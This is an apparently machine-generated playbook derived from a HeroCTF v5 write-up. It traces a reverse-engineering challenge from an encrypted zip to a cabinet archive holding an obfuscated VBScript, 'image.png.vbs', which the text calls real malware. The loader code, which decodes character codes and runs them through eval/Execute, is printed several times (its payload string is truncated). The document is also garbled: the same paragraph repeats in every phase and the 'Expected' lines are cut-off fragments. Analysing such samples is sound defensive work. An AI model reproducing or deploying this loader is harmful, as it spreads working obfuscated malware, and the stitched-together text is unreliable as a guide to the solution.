# Give My Money Back

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FC7B1E3ABAB02E78`
> Repository: siunam321/CTF-Writeups
> Original path: HeroCTF-v5/Reverse/Give-My-Money-Back/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/Reverse/Give-My-Money-Back/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `obfuscation`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

167 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

167 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Give My Money Back and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find the flag
- Find the flag (command 2)
- Find the flag (command 3)
- Deobfuscation

## Tools

python, strings, file

## Phases

### flag_recovery: Find the flag

In this challenge, we can download a file: After extracted, we see this file: Microsoft Cabinet archive data? A cabinet is a single file, usually with a .cab extension, that stores compressed files in a file library. The cabinet format is an efficient way to package multiple files because compression is performed across file boundaries, which significantly improves the compression ratio. Let's rename the extracted file: To extract .cab file, we can use cabextract: Nothing weird in description.tx

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Reverse/Give-My-Money-Back)-[2023.05.14|16:06:12(HKT)]
└> file GiveMyMoneyBack.zip
GiveMyMoneyBack.zip: Zip archive data, at least v2.0 to extract, compression method=AES Encrypted
```

**Expected:** we see this file: Microsoft Cabinet archive data? A cabinet is a single file, usually with a .

### flag_recovery: Find the flag (command 2)

In this challenge, we can download a file: After extracted, we see this file: Microsoft Cabinet archive data? A cabinet is a single file, usually with a .cab extension, that stores compressed files in a file library. The cabinet format is an efficient way to package multiple files because compression is performed across file boundaries, which significantly improves the compression ratio. Let's rename the extracted file: To extract .cab file, we can use cabextract: Nothing weird in description.tx

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Reverse/Give-My-Money-Back)-[2023.05.14|16:07:30(HKT)]
└> file edf576f75abda49a095ab28d8a822360387446ff3254544ae19c991a33125feb
edf576f75abda49a095ab28d8a822360387446ff3254544ae19c991a33125feb: Microsoft Cabinet archive data, many, 15058 bytes, 2 files, at 0x2c last modified Sun, Oct 14 2022 20:24:26 +A "description.txt" last modified Sun, Dec 08 2022 01:49:26 +A "image.png.vbs", ID 2849, number 1, 9 datablocks, 0x1203 compression
```

**Expected:** we see this file: Microsoft Cabinet archive data? A cabinet is a single file, usually with a .

### flag_recovery: Find the flag (command 3)

In this challenge, we can download a file: After extracted, we see this file: Microsoft Cabinet archive data? A cabinet is a single file, usually with a .cab extension, that stores compressed files in a file library. The cabinet format is an efficient way to package multiple files because compression is performed across file boundaries, which significantly improves the compression ratio. Let's rename the extracted file: To extract .cab file, we can use cabextract: Nothing weird in description.tx

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/Reverse/Give-My-Money-Back)-[2023.05.14|16:07:33(HKT)]
└> mv edf576f75abda49a095ab28d8a822360387446ff3254544ae19c991a33125feb stage1.cab
```

**Expected:** we see this file: Microsoft Cabinet archive data? A cabinet is a single file, usually with a .

### analysis: Deobfuscation

However, in image.png.vbs, it's a VBScript: Oh boi, it's obfuscated. Since this challenge's description said that this is a real malware, I'll deobfuscate it manually. In line 1, it declares 3 variables: Then, in line 2 - 9, it has a function: We can rename the JJKMpKZNvhsgPgMvldVBVGoiMRERTqiAEdIOcFNqY variable to strings of numbers: Next, we can see that the axEjahGoVVhnxPRQQDPPaiTXLQhUIRhouDwwHvOyp variable is spliting the stringsOfNumbers with delimiter * (chr(eVaL(75684/1802)) = *). So, let'

Documented artifact:
dIM jJkmPKZNvhSgPGmVLdvBVgOimreRTqiaEDiOcfNqy, AxEjAhgOVVhnXPrQQdPpAItXlqhuIRHOuDWWhvoyp, FwwcltIiESLKzggUCrjiaEUtjbmpvvGzwJNhoLFSp
Sub FncTqZirWltYCeayCzqdIRdKqrIzaKWRIZbSCprXS
JJKMpKZNvhsgPgMvldVBVGoiMRERTqiAEdIOcFNqY = "399711/3601*702350/6385*8573-8541*847693/8393*7119-7005*7714-7600*463-352*1137720/9980*214336/6698*-5139+5253*8037-7936*297045/2583*[...]*2065-2024"
axEjahGoVVhnxPRQQDPPaiTXLQhUIRhouDwwHvOyp = splIt(jjkMPKzNVhSgpGmvLdVBVGOimrerTQIaeDiocFNQY, chr(eVaL(75684/1802)))
for each MqNbrDAQjYRIwUnepBXnOsmlQlLuaaeTTwAchSFjz In AxEjahGovVHNxprqQdPPAITXLqhuiRHOuDwwhVOyP
FWwCltIiEsLkZgGUCRjiAEuTJbMpVVgZwJNhOLFSp = fwWCLtIieslKZgGUcrjIaEUTJBmPvvgZwjNHoLfSp & Chr(eVaL(MqnBrdaqjYRIwUnEPBxnoSMlqLluAaeTtwAchSFJz))
NEXT
lxtvaQuFKFKhmxjWgYFOSFuWJcYbTRdpUPuDAdnmD
end SUb
SUb LXTvAQufKFkHMxJwGYFOsFUwJcYBTRDPuPUdadnmD
eval(eXecUTe(fwwCltiieslkzggUCrJIaeUtjBmPvvGZwJNHoLFsp))
enD sUB
FnCtqZiRWLtyCeayCzQdIrDKqrIZAkwRIzBsCpRXs

**Expected:** return the second stage payload! stage2.

### analysis: Deobfuscation (command 2)

However, in image.png.vbs, it's a VBScript: Oh boi, it's obfuscated. Since this challenge's description said that this is a real malware, I'll deobfuscate it manually. In line 1, it declares 3 variables: Then, in line 2 - 9, it has a function: We can rename the JJKMpKZNvhsgPgMvldVBVGoiMRERTqiAEdIOcFNqY variable to strings of numbers: Next, we can see that the axEjahGoVVhnxPRQQDPPaiTXLQhUIRhouDwwHvOyp variable is spliting the stringsOfNumbers with delimiter * (chr(eVaL(75684/1802)) = *). So, let'

Documented artifact:
dIM jJkmPKZNvhSgPGmVLdvBVgOimreRTqiaEDiOcfNqy, AxEjAhgOVVhnXPrQQdPpAItXlqhuIRHOuDWWhvoyp, FwwcltIiESLKzggUCrjiaEUtjbmpvvGzwJNhoLFSp

**Expected:** return the second stage payload! stage2.

### analysis: Deobfuscation (command 3)

However, in image.png.vbs, it's a VBScript: Oh boi, it's obfuscated. Since this challenge's description said that this is a real malware, I'll deobfuscate it manually. In line 1, it declares 3 variables: Then, in line 2 - 9, it has a function: We can rename the JJKMpKZNvhsgPgMvldVBVGoiMRERTqiAEdIOcFNqY variable to strings of numbers: Next, we can see that the axEjahGoVVhnxPRQQDPPaiTXLQhUIRhouDwwHvOyp variable is spliting the stringsOfNumbers with delimiter * (chr(eVaL(75684/1802)) = *). So, let'

Documented artifact:
Sub FncTqZirWltYCeayCzqdIRdKqrIzaKWRIZbSCprXS
JJKMpKZNvhsgPgMvldVBVGoiMRERTqiAEdIOcFNqY = "399711/3601*702350/6385*8573-8541*847693/8393*7119-7005*7714-7600*463-352*1137720/9980*214336/6698*-5139+5253*8037-7936*297045/2583*[...]*2065-2024"
axEjahGoVVhnxPRQQDPPaiTXLQhUIRhouDwwHvOyp = splIt(jjkMPKzNVhSgpGmvLdVBVGOimrerTQIaeDiocFNQY, chr(eVaL(75684/1802)))
for each MqNbrDAQjYRIwUnepBXnOsmlQlLuaaeTTwAchSFjz In AxEjahGovVHNxprqQdPPAITXLqhuiRHOuDwwhVOyP
FWwCltIiEsLkZgGUCRjiAEuTJbMpVVgZwJNhOLFSp = fwWCLtIieslKZgGUcrjIaEUTJBmPvvgZwjNHoLfSp & Chr(eVaL(MqnBrdaqjYRIwUnEPBxnoSMlqLluAaeTtwAchSFJz))
NEXT
lxtvaQuFKFKhmxjWgYFOSFuWJcYbTRdpUPuDAdnmD
end SUb

**Expected:** return the second stage payload! stage2.

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HeroCTF-v5/Reverse/Give-My-Money-Back/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HeroCTF-v5/Reverse/Give-My-Money-Back/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
